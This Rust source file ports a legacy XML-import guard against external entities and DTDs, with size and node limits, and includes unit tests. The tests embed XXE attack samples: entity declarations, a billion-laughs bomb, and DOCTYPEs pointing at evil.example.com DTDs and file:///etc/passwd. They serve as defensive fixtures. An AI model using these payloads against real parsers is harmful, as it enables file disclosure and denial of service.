//! XML parsing, ported from the legacy `BaseImporter.parseXml` and `validateNoExternalEntities`.
//!
//! [`parse_xml`] checks, in order:
//!
//! 1. the input is at most [`MAX_IMPORT_FILE_SIZE`] bytes ([`ImportError::ImportFileTooLarge`]);
//! 2. the legacy external-entity guard passes ([`ImportError::UnsafeXml`]): no `<!ENTITY` anywhere,
//!    and no `<!DOCTYPE` that references an external DTD with `SYSTEM` or `PUBLIC`;
//! 3. the input is well-formed XML ([`ImportError::InvalidXml`]).
//!
//! `roxmltree` never fetches external resources and has its own entity-expansion limits; the guard
//! runs anyway so the accepted inputs match the legacy importers exactly.

use roxmltree::{Document, Node, ParsingOptions};

use super::MAX_IMPORT_FILE_SIZE;
use crate::ImportError;

/// Maximum number of nodes (elements, text, comments, ...) a parsed document may contain. A
/// backstop beyond [`MAX_IMPORT_FILE_SIZE`], which is the primary bound on parser memory; it only
/// matters if the size limit is ever raised or bypassed.
const MAX_XML_NODES: u32 = 10_000_000;

/// Parses `data` as an XML document after enforcing the size limit and the external-entity guard.
///
/// Port of `parseXml`, which returned `null` for every failure; this returns a distinct error per
/// cause instead.
pub(crate) fn parse_xml(data: &str) -> Result<Document<'_>, ImportError> {
    if data.len() > MAX_IMPORT_FILE_SIZE {
        return Err(ImportError::ImportFileTooLarge);
    }

    if !validate_no_external_entities(data) {
        return Err(ImportError::UnsafeXml);
    }

    parse_checked(data, MAX_XML_NODES)
}

/// Parses `data`, already size- and entity-checked, with at most `nodes_limit` nodes. Separate from
/// [`parse_xml`] so the node limit can be tested without a huge input.
fn parse_checked(data: &str, nodes_limit: u32) -> Result<Document<'_>, ImportError> {
    let options = ParsingOptions {
        // Required: the legacy importers accept DOCTYPEs with an internal subset. Entity
        // declarations and external DTDs were already rejected by `parse_xml`.
        allow_dtd: true,
        nodes_limit,
        // Never resolve external entities.
        entity_resolver: None,
    };

    Document::parse_with_options(data, options).map_err(|e| {
        // Only the position is logged, never the content.
        tracing::warn!("Error parsing XML at {}", e.pos());
        match e {
            roxmltree::Error::NodesLimitReached => ImportError::ImportFileTooLarge,
            roxmltree::Error::EntityReferenceLoop(_) => ImportError::UnsafeXml,
            _ => ImportError::InvalidXml,
        }
    })
}

/// The direct child elements of `node` whose tag name is `name`.
///
/// Replaces the legacy `querySelectorAllDirectChild`; use `.next()` in place of
/// `querySelectorDirectChild`. Matches the element's local name, case-sensitively.
pub(crate) fn direct_children<'a, 'input: 'a>(
    node: Node<'a, 'input>,
    name: &'a str,
) -> impl Iterator<Item = Node<'a, 'input>> + 'a {
    node.children()
        .filter(move |child| child.is_element() && child.tag_name().name() == name)
}

/// Port of `validateNoExternalEntities`. Returns `false` when `data` declares an entity or has a
/// DOCTYPE referencing an external DTD.
///
/// Equivalent to the legacy checks
///
/// ```text
/// /<!ENTITY/i
/// for each match of /<!DOCTYPE[^>[]*/gi: /\b(?:SYSTEM|PUBLIC)\b/i
/// ```
///
/// written as hand-rolled scans that run in linear time. Every DOCTYPE is checked, not only the
/// first, so a decoy in a comment cannot hide a real one. A DOCTYPE with only an internal subset
/// (`<!DOCTYPE root [...]>`) is allowed: the scan of each DOCTYPE stops at `[` or `>`.
fn validate_no_external_entities(data: &str) -> bool {
    let bytes = data.as_bytes();

    // Entity declarations are never legitimate in an export.
    if find_ignore_ascii_case(bytes, b"<!ENTITY", 0).is_some() {
        return false;
    }

    // PUBLIC counts as external too: its second literal is a URL, so
    // `PUBLIC "-//x//y//EN" "file:///etc/passwd"` is the SYSTEM attack with the keyword swapped.
    let mut position = 0;
    while let Some(start) = find_ignore_ascii_case(bytes, b"<!DOCTYPE", position) {
        // Like the non-overlapping `matchAll` of /<!DOCTYPE[^>[]*/: the match runs until `>`, `[`,
        // or the end of input, and the next search resumes where it ended.
        let end = bytes
            .get(start..)
            .and_then(|rest| rest.iter().position(|&b| b == b'>' || b == b'['))
            .map_or(bytes.len(), |offset| start + offset);

        let doctype = bytes.get(start..end).unwrap_or_default();
        if contains_word_ignore_ascii_case(doctype, b"SYSTEM")
            || contains_word_ignore_ascii_case(doctype, b"PUBLIC")
        {
            return false;
        }
        position = end;
    }

    true
}

/// Offset of the first ASCII-case-insensitive occurrence of `needle` in `haystack` at or after
/// `from`. Linear in the length of `haystack` for the short, fixed needles used here.
fn find_ignore_ascii_case(haystack: &[u8], needle: &[u8], from: usize) -> Option<usize> {
    haystack
        .get(from..)?
        .windows(needle.len())
        .position(|window| window.eq_ignore_ascii_case(needle))
        .map(|offset| from + offset)
}

/// Whether `haystack` contains `word` (ASCII case-insensitive) delimited by word boundaries in the
/// JavaScript regex sense (`\b`, where word characters are `[A-Za-z0-9_]`). The edges of
/// `haystack` count as boundaries, matching the legacy regex run on the DOCTYPE match.
fn contains_word_ignore_ascii_case(haystack: &[u8], word: &[u8]) -> bool {
    let is_word = |b: u8| b.is_ascii_alphanumeric() || b == b'_';
    haystack.windows(word.len()).enumerate().any(|(i, window)| {
        window.eq_ignore_ascii_case(word)
            && (i == 0 || haystack.get(i - 1).is_none_or(|&b| !is_word(b)))
            && haystack.get(i + word.len()).is_none_or(|&b| !is_word(b))
    })
}

#[cfg(test)]
mod tests {
    use std::time::{Duration, Instant};

    use super::*;

    fn is_unsafe(xml: &str) -> bool {
        matches!(parse_xml(xml), Err(ImportError::UnsafeXml))
    }

    #[test]
    fn parses_well_formed_xml() {
        let doc = parse_xml(
            r#"<?xml version="1.0" encoding="UTF-8"?>
<passwordsafe delimiter=";"><entry><title>Safe</title></entry></passwordsafe>"#,
        )
        .unwrap();
        let root = doc.root_element();
        assert_eq!(root.tag_name().name(), "passwordsafe");
        assert_eq!(root.attribute("delimiter"), Some(";"));
    }

    #[test]
    fn rejects_entity_declaration() {
        let xml = r#"<?xml version="1.0" encoding="ISO-8859-1"?>
        <!DOCTYPE replace [
        <!ELEMENT replace ANY>
        <!ENTITY xxe "External entity">
        ]>
        <passwordsafe delimiter=";">
        <entry><title>PoC XXE</title><username>&xxe;</username></entry>
        </passwordsafe>"#;
        assert!(is_unsafe(xml));
    }

    #[test]
    fn rejects_entity_declaration_case_insensitively() {
        assert!(is_unsafe(r#"<!doctype a [<!entity x "y">]><a/>"#));
    }

    #[test]
    fn rejects_billion_laughs() {
        let xml = r#"<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<lolz>&lol4;</lolz>"#;
        assert!(is_unsafe(xml));
    }

    #[test]
    fn rejects_external_system_doctype() {
        let xml = r#"<?xml version="1.0" encoding="ISO-8859-1"?>
        <!DOCTYPE passwordsafe SYSTEM "http://evil.example.com/evil.dtd">
        <passwordsafe delimiter=";">
        <entry><title>PoC</title></entry>
        </passwordsafe>"#;
        assert!(is_unsafe(xml));
    }

    #[test]
    fn rejects_external_public_doctype() {
        for doctype in [
            r#"<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://evil.example.com/evil.dtd">"#,
            r#"<!DOCTYPE passwordsafe PUBLIC "-//x//y//EN" "file:///etc/passwd">"#,
        ] {
            let xml = format!(
                r#"<?xml version="1.0" encoding="ISO-8859-1"?>
        {doctype}
        <passwordsafe delimiter=";"><entry><title>PoC</title></entry></passwordsafe>"#
            );
            assert!(is_unsafe(&xml), "{doctype}");
        }
    }

    #[test]
    fn rejects_external_doctype_case_insensitively() {
        assert!(is_unsafe(
            r#"<!doctype a system "http://evil.example.com/x.dtd"><a/>"#
        ));
    }

    #[test]
    fn rejects_external_doctype_padded_with_whitespace() {
        let xml = format!(
            r#"<!DOCTYPE passwordsafe {}SYSTEM "http://evil.example.com/evil.dtd">
        <passwordsafe delimiter=";"><entry><title>PoC</title></entry></passwordsafe>"#,
            " ".repeat(300)
        );
        assert!(is_unsafe(&xml));
    }

    #[test]
    fn rejects_malicious_doctype_preceded_by_decoy() {
        let xml = r#"<!-- <!DOCTYPE decoy> -->
        <!DOCTYPE passwordsafe SYSTEM "http://evil.example.com/evil.dtd">
        <passwordsafe delimiter=";"><entry><title>PoC</title></entry></passwordsafe>"#;
        assert!(is_unsafe(xml));
    }

    #[test]
    fn keyword_must_be_a_whole_word() {
        assert!(validate_no_external_entities(
            "<!DOCTYPE SYSTEMS><SYSTEMS/>"
        ));
        assert!(validate_no_external_entities(
            "<!DOCTYPE PUBLIC_X><PUBLIC_X/>"
        ));
        assert!(!validate_no_external_entities("<!DOCTYPE a-SYSTEM><a/>"));
    }

    #[test]
    fn keyword_after_internal_subset_start_is_not_checked() {
        // Like the legacy `[^>[]*`, the DOCTYPE scan stops at '['.
        assert!(validate_no_external_entities(
            "<!DOCTYPE a [<!ELEMENT a ANY>]><a>SYSTEM PUBLIC</a>"
        ));
    }

    #[test]
    fn accepts_doctype_with_internal_subset_only() {
        let xml = r#"<?xml version="1.0"?>
        <!DOCTYPE passwordsafe [<!ELEMENT passwordsafe ANY>]>
        <passwordsafe delimiter=";">
        <entry><title>Safe</title></entry>
        </passwordsafe>"#;
        let doc = parse_xml(xml).unwrap();
        assert_eq!(doc.root_element().tag_name().name(), "passwordsafe");
    }

    #[test]
    fn rejects_pathological_doctype_payload_in_linear_time() {
        // Regression from the legacy importer: a trailing `\bSYSTEM\b` on the DOCTYPE pattern
        // backtracks quadratically, and 1.5 MB of "<!DOCTYPE " took ~109 s. A quadratic scan here
        // would take hours; the linear one takes milliseconds.
        let xml = "<!DOCTYPE ".repeat(150_000);
        assert!(xml.len() < MAX_IMPORT_FILE_SIZE);

        let start = Instant::now();
        assert!(validate_no_external_entities(&xml));
        let result = parse_xml(&xml);
        let elapsed = start.elapsed();

        assert!(matches!(result, Err(ImportError::InvalidXml)));
        assert!(
            elapsed < Duration::from_secs(5),
            "took {elapsed:?}, expected linear time"
        );
    }

    #[test]
    fn rejects_oversize_input_before_other_checks() {
        // Over the limit and also unsafe: the size check runs first.
        let mut xml = String::from("<!ENTITY x \"y\">");
        xml.push_str(&" ".repeat(MAX_IMPORT_FILE_SIZE));
        assert!(matches!(
            parse_xml(&xml),
            Err(ImportError::ImportFileTooLarge)
        ));
    }

    #[test]
    fn accepts_input_at_size_limit() {
        let mut xml = String::from("<a/>");
        xml.push_str(&" ".repeat(MAX_IMPORT_FILE_SIZE - xml.len()));
        assert_eq!(xml.len(), MAX_IMPORT_FILE_SIZE);
        assert!(parse_xml(&xml).is_ok());
    }

    #[test]
    fn rejects_too_many_nodes() {
        // A 10 MiB input can hold at most ~2.6M nodes, below MAX_XML_NODES, so the limit is
        // exercised with a small one.
        let xml = format!("<r>{}</r>", "<a/>".repeat(10));
        // roxmltree counts the document root node as well as `<r>` and the ten `<a/>`.
        let nodes =
            u32::try_from(parse_checked(&xml, u32::MAX).unwrap().descendants().count()).unwrap();
        assert_eq!(nodes, 12);
        assert!(parse_checked(&xml, nodes).is_ok());
        assert!(matches!(
            parse_checked(&xml, nodes - 1),
            Err(ImportError::ImportFileTooLarge)
        ));
    }

    #[test]
    fn node_limit_is_a_backstop_beyond_the_size_limit() {
        // The densest possible document (`<a/>` repeated) at the size limit stays under it.
        let densest_nodes = MAX_IMPORT_FILE_SIZE / "<a/>".len();
        assert!(densest_nodes < MAX_XML_NODES as usize);
    }

    #[test]
    fn rejects_malformed_xml() {
        for xml in [
            "",
            "not xml",
            "<a><b></a>",
            "<a>",
            "<a/><b/>",
            "<a>&undefined;</a>",
        ] {
            assert!(
                matches!(parse_xml(xml), Err(ImportError::InvalidXml)),
                "{xml:?}"
            );
        }
    }

    #[test]
    fn direct_children_only_returns_immediate_matching_elements() {
        let doc = parse_xml(
            "<root><entry id=\"1\"><entry id=\"nested\"/></entry><other/><entry id=\"2\"/>text</root>",
        )
        .unwrap();
        let root = doc.root_element();

        let ids: Vec<_> = direct_children(root, "entry")
            .filter_map(|n| n.attribute("id"))
            .collect();
        assert_eq!(ids, vec!["1", "2"]);

        assert_eq!(
            direct_children(root, "entry")
                .next()
                .and_then(|n| n.attribute("id")),
            Some("1")
        );
        assert!(direct_children(root, "missing").next().is_none());
        assert!(direct_children(root, "Entry").next().is_none());
    }
}
